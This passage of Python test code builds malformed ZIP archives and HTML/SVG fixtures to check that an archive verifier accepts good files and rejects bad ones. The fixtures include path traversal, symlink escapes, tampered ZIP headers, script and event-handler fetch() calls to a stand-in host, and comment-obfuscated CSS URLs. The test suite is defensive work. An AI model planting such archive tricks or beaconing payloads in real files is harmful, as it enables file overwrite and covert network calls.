            found=False
            while pos >= 0:
                name_len,extra_len,comment_len=struct.unpack_from("<HHH",raw,pos+28)
                name_start=pos+46
                name=bytes(raw[name_start:name_start+name_len]).decode("utf-8")
                if name == member:
                    raw[name_start+name_len:name_start+name_len]=suffix
                    struct.pack_into("<H",raw,pos+28,name_len+len(suffix))
                    found=True
                    break
                pos += 46+name_len+extra_len+comment_len
                pos=raw.find(b"PK\x01\x02",pos)
            if not found: raise AssertionError(f"central entry not found: {member}")
            eocd=raw.rfind(b"PK\x05\x06")
            if eocd < 0: raise AssertionError("EOCD not found after central-name patch")
            cd_size=struct.unpack_from("<I",raw,eocd+12)[0]
            struct.pack_into("<I",raw,eocd+12,cd_size+len(suffix))
            open(path,"wb").write(raw)

        def unicode_path_fixture(name, unicode_name, local_only=False):
            path=d+"/"+name+".zip"
            with zipfile.ZipFile(path,"w") as out:
                for member,body in full_blobs.items():
                    info=zipfile.ZipInfo(member)
                    if member=="README.md":
                        raw_name=member.encode("ascii")
                        encoded_name=unicode_name.encode("utf-8")
                        payload=bytes([1])+struct.pack("<I",zlib.crc32(raw_name)&0xffffffff)+encoded_name
                        info.extra=struct.pack("<HH",0x7075,len(payload))+payload
                    out.writestr(info,body)
            if local_only:
                raw=bytearray(open(path,"rb").read())
                eocd=raw.rfind(b"PK\x05\x06")
                if eocd < 0: raise AssertionError("Unicode Path fixture EOCD not found")
                cd_offset=struct.unpack_from("<I",raw,eocd+16)[0]
                cd_size=struct.unpack_from("<I",raw,eocd+12)[0]
                pos=cd_offset
                cd_end=cd_offset+cd_size
                while pos < cd_end:
                    if raw[pos:pos+4] != b"PK\x01\x02":
                        raise AssertionError("invalid central directory while patching Unicode Path fixture")
                    name_len,extra_len,comment_len=struct.unpack_from("<HHH",raw,pos+28)
                    name_start=pos+46
                    member=bytes(raw[name_start:name_start+name_len]).decode("ascii")
                    next_pos=pos+46+name_len+extra_len+comment_len
                    if member=="README.md":
                        extra_start=name_start+name_len
                        del raw[extra_start:extra_start+extra_len]
                        struct.pack_into("<H",raw,pos+30,0)
                        eocd=raw.rfind(b"PK\x05\x06")
                        cd_size=struct.unpack_from("<I",raw,eocd+12)[0]
                        struct.pack_into("<I",raw,eocd+12,cd_size-extra_len)
                        break
                    pos=next_pos
                else:
                    raise AssertionError("Unicode Path central entry not found")
                open(path,"wb").write(raw)
            return path

        unicode_path_positive=unicode_path_fixture("unicode_path_positive","README.md")
        with patch("shutil.which",return_value=None):
            unicode_path_outcome=verify(unicode_path_positive)
        if unicode_path_outcome.get("result")!="PASS":
            raise AssertionError(f"unicode_path_positive: expected PASS, got {unicode_path_outcome!r}")
        results["unicode_path_positive"]="ACCEPTED_AS_EXPECTED"
        unicode_path_local_only=unicode_path_fixture("unicode_path_local_only","README.md",local_only=True)
        unicode_path_mismatch=unicode_path_fixture("unicode_path_mismatch","shadow.md",local_only=True)

        size_underflow=mutated("declared_size_underflow",change=lambda x:x.update({"README.md":b"A"*(1024*1024)}),refresh=True,compression=zipfile.ZIP_STORED)
        prefix_crc=zlib.crc32(b"A"*1024) & 0xffffffff
        patch_local(size_underflow,"README.md",14,"<I",prefix_crc)
        patch_local(size_underflow,"README.md",22,"<I",1024)
        patch_central(size_underflow,"README.md",16,"<I",prefix_crc)
        patch_central(size_underflow,"README.md",24,"<I",1024)
        deflated_underflow=mutated("deflated_size_underflow",change=lambda x:x.update({"README.md":b"A"*(1024*1024)}),refresh=True,compression=zipfile.ZIP_DEFLATED)
        patch_local(deflated_underflow,"README.md",14,"<I",prefix_crc)
        patch_local(deflated_underflow,"README.md",22,"<I",1024)
        patch_central(deflated_underflow,"README.md",16,"<I",prefix_crc)
        patch_central(deflated_underflow,"README.md",24,"<I",1024)
        def patch_unix_mode(path, mode):
            patch_central(path,"README.md",5,"<B",3)
            patch_central(path,"README.md",38,"<I",(mode & 0xffff) << 16)

        def patch_dos_directory(path):
            # DOS/FAT archives encode the directory attribute in the low byte.
            patch_central(path,"README.md",5,"<B",0)
            patch_central(path,"README.md",38,"<I",0x10)

        regular_positive=mutated("member_type_regular_positive")
        patch_unix_mode(regular_positive,stat.S_IFREG | 0o600)
        unspecified_positive=mutated("member_type_unspecified_positive")
        patch_unix_mode(unspecified_positive,0)
        positive_verify_calls = 0
        def require_positive_fixture(name, path):
            nonlocal positive_verify_calls
            outcome = verify(path)
            positive_verify_calls += 1
            if not isinstance(outcome, dict) or outcome.get("result") != "PASS":
                raise AssertionError(f"{name}: expected PASS, got {outcome!r}")
            results[name] = "ACCEPTED_AS_EXPECTED"

        with patch("shutil.which", return_value=None):
            require_positive_fixture("member_type_regular_positive", regular_positive)
            require_positive_fixture("member_type_unspecified_positive", unspecified_positive)

        if positive_verify_calls != 2:
            raise AssertionError(f"positive fixture verifier calls: expected 2, got {positive_verify_calls}")
        results["positive_fixture_verification_invocations"] = positive_verify_calls

        special_members = [
            ("member_type_character_device", stat.S_IFCHR),
            ("member_type_fifo", stat.S_IFIFO),
            ("member_type_socket", stat.S_IFSOCK),
            ("member_type_block_device", stat.S_IFBLK),
        ]
        for fixture_name, file_type in special_members:
            path=mutated(fixture_name)
            patch_unix_mode(path,file_type | 0o600)
            try: verify(path)
            except Reject as e:
                if "unsupported ZIP member type" not in str(e):
                    raise AssertionError(f"{fixture_name}: wrong rejection: {e}")
            else: raise AssertionError(f"{fixture_name}: special member unexpectedly accepted")
            results[fixture_name]="REJECTED_AS_EXPECTED"

        directory_mismatch=mutated("member_type_directory_name_mismatch")
        patch_unix_mode(directory_mismatch,stat.S_IFDIR | 0o700)
        try: verify(directory_mismatch)
        except Reject as e:
            if "ZIP directory/file type mismatch" not in str(e):
                raise AssertionError(f"member_type_directory_name_mismatch: wrong rejection: {e}")
        else: raise AssertionError("directory/file type mismatch unexpectedly accepted")
        results["member_type_directory_name_mismatch"]="REJECTED_AS_EXPECTED"

        dos_directory=mutated("member_type_dos_directory")
        patch_dos_directory(dos_directory)
        try: verify(dos_directory)
        except Reject as e:
            if "ZIP directory/file type mismatch" not in str(e):
                raise AssertionError(f"member_type_dos_directory: wrong rejection: {e}")
        else: raise AssertionError("DOS directory attribute unexpectedly accepted")
        results["member_type_dos_directory"]="REJECTED_AS_EXPECTED"

        central_nul_suffix=mutated("central_filename_nul_suffix")
        patch_central_name_suffix(central_nul_suffix,"README.md",b"\x00shadow")

        unsupported=mutated("unsupported")
        patch_central(unsupported,"README.md",10,"<H",99)
        encrypted=mutated("encrypted")
        patch_central(encrypted,"README.md",8,"<H",1)
        unsupported_flags=mutated("unsupported_flags")
        patch_local(unsupported_flags,"README.md",6,"<H",0x40)
        patch_central(unsupported_flags,"README.md",8,"<H",0x40)
        central_overlap=mutated("member_central_overlap")
        patch_central(central_overlap,"README.md",20,"<I",MAX_ARCHIVE_BYTES)
        orphan_local_record=mutated("orphan_local_record")
        orphan_name=b"orphan.bin"
        orphan_payload=b"x"
        orphan_crc=zlib.crc32(orphan_payload) & 0xffffffff
        orphan_record=struct.pack("<IHHHHHIIIHH",0x04034B50,20,0,zipfile.ZIP_STORED,0,0,orphan_crc,len(orphan_payload),len(orphan_payload),len(orphan_name),0)+orphan_name+orphan_payload
        orphan_raw=bytearray(open(orphan_local_record,"rb").read())
        orphan_eocd=orphan_raw.rfind(b"PK\x05\x06")
        if orphan_eocd < 0: raise AssertionError("orphan fixture EOCD not found")
        orphan_cd_offset=struct.unpack_from("<I",orphan_raw,orphan_eocd+16)[0]
        orphan_raw[orphan_cd_offset:orphan_cd_offset]=orphan_record
        struct.pack_into("<I",orphan_raw,orphan_eocd+len(orphan_record)+16,orphan_cd_offset+len(orphan_record))
        open(orphan_local_record,"wb").write(orphan_raw)

        region_overlap=mutated("member_region_overlap")
        with zipfile.ZipFile(region_overlap) as zf:
            ordered=sorted(zf.infolist(),key=lambda item:item.header_offset)
            first,second=ordered[0],ordered[1]
            with open(region_overlap,"rb") as source:
                source.seek(first.header_offset)
                local=source.read(30)
            _sig,_ver,_flags,_method,_time,_date,_crc,_cs,_fs,name_len,extra_len=struct.unpack("<IHHHHHIIIHH",local)
            data_start=first.header_offset+30+name_len+extra_len
            extended_size=second.header_offset-data_start+1
        patch_local(region_overlap,first.filename,18,"<I",extended_size)
        patch_local(region_overlap,first.filename,22,"<I",extended_size)
        patch_central(region_overlap,first.filename,20,"<I",extended_size)
        patch_central(region_overlap,first.filename,24,"<I",extended_size)
        crc=mutated("crc")
        with zipfile.ZipFile(crc) as zf:
            target=next(i for i in zf.infolist() if i.filename=="README.md")
            patch_central(crc,"README.md",16,"<I",(target.CRC ^ 1) & 0xffffffff)
        deflated_path=d+"/deflated_positive.zip"
        with zipfile.ZipFile(deflated_path,"w",compression=zipfile.ZIP_DEFLATED) as out:
            for name,body in full_blobs.items(): out.writestr(name,body)
        with patch("shutil.which", return_value=None):
            deflated_outcome=verify(deflated_path)
        if deflated_outcome.get("result")!="PASS":
            raise AssertionError(f"deflated_positive: expected PASS, got {deflated_outcome!r}")
        results["deflated_positive"]="ACCEPTED_AS_EXPECTED"
        # Archive-level SVG encoding regressions; share the named result ledger.
        svg_sample='<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><text>é</text></svg>'
        svg_utf8=svg_sample.encode("utf-8")
        svg_good={
            "svg_utf8":svg_utf8,
            "svg_utf8_bom":b"\xef\xbb\xbf"+svg_utf8,
            "svg_utf8_decl":b'<?xml version="1.0" encoding="UTF-8"?>'+svg_utf8,
            "svg_utf8_bom_decl":b"\xef\xbb\xbf"+b'<?xml version="1.0" encoding="utf-8"?>'+svg_utf8,
            "svg_local_fragment_href":b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><defs><linearGradient id="local"/></defs><image href="#local"/></svg>',
        }
        for name,body in svg_good.items():
            path=mutated(name,change=lambda x,body=body:x.update({"scene-02.svg":body}),refresh=True)
            with patch("shutil.which", return_value=None):
                outcome=verify(path)
            if outcome.get("result")!="PASS":
                raise AssertionError(f"{name}: expected PASS, got {outcome!r}")
            results[name]="ACCEPTED_AS_EXPECTED"
        html_imagesrcset_local=mutated("html_imagesrcset_local",change=lambda x:x.update({"pilot-video.html":b'<link rel="preload" as="image" imagesrcset="scene-01.svg 1x, scene-02.svg 2x">'+full_blobs["pilot-video.html"]}),refresh=True)
        with patch("shutil.which", return_value=None):
            html_outcome=verify(html_imagesrcset_local)
        if html_outcome.get("result")!="PASS":
            raise AssertionError(f"html_imagesrcset_local: expected PASS, got {html_outcome!r}")
        results["html_imagesrcset_local"]="ACCEPTED_AS_EXPECTED"
        html_script_control=mutated("html_script_parsed_control",refresh=True)
        with patch("shutil.which", return_value=None):
            control_outcome=verify(html_script_control)
        if control_outcome.get("result")!="PASS":
            raise AssertionError(f"html_script_parsed_control: expected PASS, got {control_outcome!r}")
        results["html_script_parsed_control"]="ACCEPTED_AS_EXPECTED"
        svg_bad=[
            ("svg_double_bom",b"\xef\xbb\xbf\xef\xbb\xbf"+svg_utf8,"SVG contains repeated UTF-8 BOM"),
            ("svg_double_bom_utf8_decl",b"\xef\xbb\xbf\xef\xbb\xbf"+b'<?xml version="1.0" encoding="UTF-8"?>'+svg_utf8,"SVG contains repeated UTF-8 BOM"),
            ("svg_double_bom_latin1_decl",b"\xef\xbb\xbf\xef\xbb\xbf"+b'<?xml version="1.0" encoding="ISO-8859-1"?>'+svg_utf8,"SVG contains repeated UTF-8 BOM"),
            ("svg_triple_bom",b"\xef\xbb\xbf\xef\xbb\xbf\xef\xbb\xbf"+svg_utf8,"SVG contains repeated UTF-8 BOM"),
            ("svg_utf16",svg_sample.encode("utf-16"),"SVG is not UTF-8"),
            ("svg_utf16le",svg_sample.replace("é","e").encode("utf-16le"),"SVG contains NUL"),
            ("svg_utf32",svg_sample.encode("utf-32"),"SVG is not UTF-8"),
            ("svg_invalid_utf8",svg_utf8.replace("é".encode("utf-8"),b"\xff"),"SVG is not UTF-8"),
            ("svg_embedded_nul",svg_utf8.replace(b"<text>",b"<text>\x00"),"SVG contains NUL"),
            ("svg_decl_latin1",b'<?xml version="1.0" encoding="ISO-8859-1"?>'+svg_utf8,"SVG encoding declaration must be UTF-8"),
            ("svg_decl_ascii",b'<?xml version="1.0" encoding="US-ASCII"?>'+svg_utf8,"SVG encoding declaration must be UTF-8"),
            ("svg_decl_utf16",b'<?xml version="1.0" encoding="UTF-16"?>'+svg_utf8,"SVG encoding declaration must be UTF-8"),
            ("svg_malformed_xml",svg_utf8.replace(b"</text>",b"</wrong>"),"invalid SVG XML"),
        ]
        for name,body,needle in svg_bad:
            path=mutated(name,change=lambda x,body=body:x.update({"scene-02.svg":body}),refresh=True)
            try: verify(path)
            except Reject as e:
                if needle not in str(e): raise AssertionError(f"{name}: wrong rejection: {e}")
            else: raise AssertionError(f"{name}: invalid SVG unexpectedly accepted")
            results[name]="REJECTED_AS_EXPECTED"

        cases=[
            ("html_script_comment_only",mutated("html_script_comment_only",change=lambda x:x.update({"pilot-video.html":b'<!-- <script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script> --><img src="scene-01.svg">'}),refresh=True),"exactly one parsed inline script"),
            ("html_script_non_javascript_type",mutated("html_script_non_javascript_type",change=lambda x:x.update({"pilot-video.html":b'<img src="scene-01.svg"><script type="application/json">const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"script attributes are forbidden"),
            ("html_script_template_inert",mutated("html_script_template_inert",change=lambda x:x.update({"pilot-video.html":b'<img src="scene-01.svg"><template><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script></template>'}),refresh=True),"template=unsupported HTML text context"),
            ("html_script_textarea_inert",mutated("html_script_textarea_inert",change=lambda x:x.update({"pilot-video.html":b'<img src="scene-01.svg"><textarea><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script></textarea>'}),refresh=True),"textarea=unsupported HTML text context"),
            ("html_script_title_inert",mutated("html_script_title_inert",change=lambda x:x.update({"pilot-video.html":b'<img src="scene-01.svg"><title><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script></title>'}),refresh=True),"title=unsupported HTML text context"),
            ("html_image_template_inert",mutated("html_image_template_inert",change=lambda x:x.update({"pilot-video.html":b'<template><img src="scene-01.svg"></template><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"template=unsupported HTML text context"),
            ("html_image_textarea_rcdata",mutated("html_image_textarea_rcdata",change=lambda x:x.update({"pilot-video.html":b'<textarea><img src="scene-01.svg"></textarea><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"textarea=unsupported HTML text context"),
            ("html_image_title_rcdata",mutated("html_image_title_rcdata",change=lambda x:x.update({"pilot-video.html":b'<title><img src="scene-01.svg"></title><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"title=unsupported HTML text context"),
            ("html_script_noscript_unsupported",mutated("html_script_noscript_unsupported",change=lambda x:x.update({"pilot-video.html":b'<img src="scene-01.svg"><noscript><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script></noscript>'}),refresh=True),"noscript=unsupported HTML text context"),
            ("html_script_xmp_unsupported",mutated("html_script_xmp_unsupported",change=lambda x:x.update({"pilot-video.html":b'<img src="scene-01.svg"><xmp><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script></xmp>'}),refresh=True),"xmp=unsupported HTML text context"),
            ("html_script_noembed_unsupported",mutated("html_script_noembed_unsupported",change=lambda x:x.update({"pilot-video.html":b'<img src="scene-01.svg"><noembed><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script></noembed>'}),refresh=True),"noembed=unsupported HTML text context"),
            ("html_script_noframes_unsupported",mutated("html_script_noframes_unsupported",change=lambda x:x.update({"pilot-video.html":b'<img src="scene-01.svg"><noframes><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script></noframes>'}),refresh=True),"noframes=unsupported HTML text context"),
            ("html_script_plaintext_unsupported",mutated("html_script_plaintext_unsupported",change=lambda x:x.update({"pilot-video.html":b'<plaintext></plaintext><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"plaintext=unsupported HTML text context"),
            ("traversal",mutated("traversal",lambda z:z.writestr("../escape",b"x"),change=lambda x:x.pop("verification.json"),refresh=True),"unsafe archive path"),
            ("duplicate",mutated("duplicate",lambda z:z.writestr("README.md",b"x"),change=lambda x:x.pop("verification.json"),refresh=True),"duplicate ZIP member"),
            ("symlink",mutated("symlink",lambda z:(lambda i:(setattr(i,"create_system",3),setattr(i,"external_attr",(stat.S_IFLNK|0o777)<<16),z.writestr(i,b"../outside")))(zipfile.ZipInfo("link")),change=lambda x:x.pop("verification.json"),refresh=True),"symlink member"),
            ("hash",mutated("hash",change=lambda x:x.update({"README.md":b"tampered"})),"SHA-256 mismatch"),
            ("html_meta_missing_http_equiv",mutated("html_meta_missing_http_equiv",change=lambda x:x.update({"pilot-video.html":b'<meta http-equiv>'+full_blobs["pilot-video.html"]}),refresh=True),"meta[http-equiv]=missing attribute value"),
            ("html_link_missing_rel",mutated("html_link_missing_rel",change=lambda x:x.update({"pilot-video.html":b'<link rel>'+full_blobs["pilot-video.html"]}),refresh=True),"link[rel]=missing attribute value"),
            ("html_src_trailing_tokens",mutated("html_src_trailing_tokens",change=lambda x:x.update({"pilot-video.html":b'<img src="scene-01.svg https://example.invalid/x">'+full_blobs["pilot-video.html"]}),refresh=True),"unsafe local or external URL"),
            ("html_poster_trailing_tokens",mutated("html_poster_trailing_tokens",change=lambda x:x.update({"pilot-video.html":b'<video poster="scene-01.svg extra"></video>'+full_blobs["pilot-video.html"]}),refresh=True),"unsafe local or external URL"),
            ("html_href_trailing_tokens",mutated("html_href_trailing_tokens",change=lambda x:x.update({"pilot-video.html":b'<a href="#local https://example.invalid/x">x</a>'+full_blobs["pilot-video.html"]}),refresh=True),"unsafe local or external URL"),
            ("svg_animate_href",mutated("svg_animate_href",change=lambda x:x.update({"scene-02.svg":b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><image href="#local"/><animate attributeName="href" values="#local;https://example.invalid/x"/></svg>'}),refresh=True),"active SVG element"),
            ("svg_set_href",mutated("svg_set_href",change=lambda x:x.update({"scene-02.svg":b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><image href="#local"/><set attributeName="href" to="https://example.invalid/x"/></svg>'}),refresh=True),"active SVG element"),
            ("svg_animate_motion",mutated("svg_animate_motion",change=lambda x:x.update({"scene-02.svg":b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><animateMotion path="M0 0 L1 1"/></svg>'}),refresh=True),"active SVG element"),
            ("svg_animate_transform",mutated("svg_animate_transform",change=lambda x:x.update({"scene-02.svg":b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><animateTransform attributeName="transform" type="rotate" from="0" to="90"/></svg>'}),refresh=True),"active SVG element"),
            ("svg_discard",mutated("svg_discard",change=lambda x:x.update({"scene-02.svg":b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><discard begin="1s"/></svg>'}),refresh=True),"active SVG element"),
            ("svg_href_trailing_tokens",mutated("svg_href_trailing_tokens",change=lambda x:x.update({"scene-02.svg":b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><image href="#local https://example.invalid/x"/></svg>'}),refresh=True),"non-fragment SVG href"),
            ("svg_href_empty",mutated("svg_href_empty",change=lambda x:x.update({"scene-02.svg":b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><image href=""/></svg>'}),refresh=True),"empty SVG href"),
            ("svg_href_whitespace",mutated("svg_href_whitespace",change=lambda x:x.update({"scene-02.svg":b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><image href="   "/></svg>'}),refresh=True),"empty SVG href"),

            ("html_background_attribute",mutated("html_background_attribute",change=lambda x:x.update({"pilot-video.html":b'<div background="https://example.invalid/x"></div><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"legacy resource URL forbidden"),
            ("html_background_missing_value",mutated("html_background_missing_value",change=lambda x:x.update({"pilot-video.html":b'<div background></div><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"legacy resource URL forbidden"),
            ("html_empty_src",mutated("html_empty_src",change=lambda x:x.update({"pilot-video.html":b'<img src=""><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"empty URL forbidden"),
            ("html_missing_src",mutated("html_missing_src",change=lambda x:x.update({"pilot-video.html":b'<img src><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"empty URL forbidden"),
            ("html_ping_attribute",mutated("html_ping_attribute",change=lambda x:x.update({"pilot-video.html":b'<a href="#local" ping="https://example.invalid/ping">open</a><img src="scene-01.svg"><script>const pattern="scene-0\\${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"network-triggering attribute forbidden"),
            ("html_attributionsrc_attribute",mutated("html_attributionsrc_attribute",change=lambda x:x.update({"pilot-video.html":b'<img src="scene-01.svg" attributionsrc="https://example.invalid/register"><script>const pattern="scene-0\\${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"network-triggering attribute forbidden"),
            ("html_manifest_attribute",mutated("html_manifest_attribute",change=lambda x:x.update({"pilot-video.html":b'<html manifest="https://example.invalid/cache.manifest">'+full_blobs["pilot-video.html"]+b'</html>'}),refresh=True),"network-triggering attribute forbidden"),
            ("css_image_set_inline",mutated("css_image_set_inline",change=lambda x:x.update({"pilot-video.html":b'<div style="background-image:image-set(\'https://example.invalid/x\' 1x)"></div><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"CSS image-set references are forbidden"),
            ("css_image_set_comment_obfuscation",mutated("css_image_set_comment_obfuscation",change=lambda x:x.update({"pilot-video.html":b'<div style="background-image:image/**/-set(url(https://example.invalid/x) 1x)"></div><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"CSS image-set references are forbidden"),
            ("css_webkit_image_set_comment_obfuscation",mutated("css_webkit_image_set_comment_obfuscation",change=lambda x:x.update({"pilot-video.html":b'<style>.x{background-image:-webkit-image/**/-set("https://example.invalid/x" 1x)}</style><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"CSS image-set references are forbidden"),
            ("css_url_comment_obfuscation",mutated("css_url_comment_obfuscation",change=lambda x:x.update({"pilot-video.html":b'<div style="background:u/**/rl(https://example.invalid/x)"></div><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"non-fragment CSS URL"),
            ("css_webkit_image_set_inline",mutated("css_webkit_image_set_inline",change=lambda x:x.update({"pilot-video.html":b'<div style="background-image:-webkit-image-set(\'https://example.invalid/x\' 1x)"></div><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"CSS image-set references are forbidden"),
            ("css_image_set_style_block",mutated("css_image_set_style_block",change=lambda x:x.update({"pilot-video.html":b'<style>.x{background-image:image-set("https://example.invalid/x" 1x)}</style><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"CSS image-set references are forbidden"),
            ("css_webkit_image_set_style_block",mutated("css_webkit_image_set_style_block",change=lambda x:x.update({"pilot-video.html":b'<style>.x{background-image:-webkit-image-set("https://example.invalid/x" 1x)}</style><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"CSS image-set references are forbidden"),
            ("svg_css_image_set",mutated("svg_css_image_set",change=lambda x:x.update({"scene-02.svg":b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><style>.x{fill:image-set("https://example.invalid/x" 1x)}</style></svg>'}),refresh=True),"CSS image-set references are forbidden"),
            ("remote",mutated("remote",change=lambda x:x.update({"pilot-video.html":b'<img src="https://example.invalid/x"><img src="scene-01.svg"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"HTML external/active"),
            ("inline_network",mutated("inline_network",change=lambda x:x.update({"pilot-video.html":b'<img src="scene-01.svg"><script>fetch("https://example.invalid");const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"inline script contains network"),
            ("event_handler",mutated("event_handler",change=lambda x:x.update({"pilot-video.html":b'<img src="scene-01.svg" onerror="fetch(\'https://example.invalid\')"><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'}),refresh=True),"active event handler"),
            ("svg_script",mutated("svg_script",change=lambda x:x.update({"scene-02.svg":b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><script>fetch(\'https://example.invalid\')</script></svg>'}),refresh=True),"active SVG element"),
            ("svg_foreign_object",mutated("svg_foreign_object",change=lambda x:x.update({"scene-02.svg":b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><foreignObject width="1" height="1"/></svg>'}),refresh=True),"active SVG element"),
            ("svg_event_handler",mutated("svg_event_handler",change=lambda x:x.update({"scene-02.svg":b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><rect onload="fetch(\'https://example.invalid\')"/></svg>'}),refresh=True),"SVG event handler"),
            ("svg_data_css",mutated("svg_data_css",change=lambda x:x.update({"scene-02.svg":b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><rect style="fill:url(data:text/html,boom)"/></svg>'}),refresh=True),"non-fragment CSS URL"),
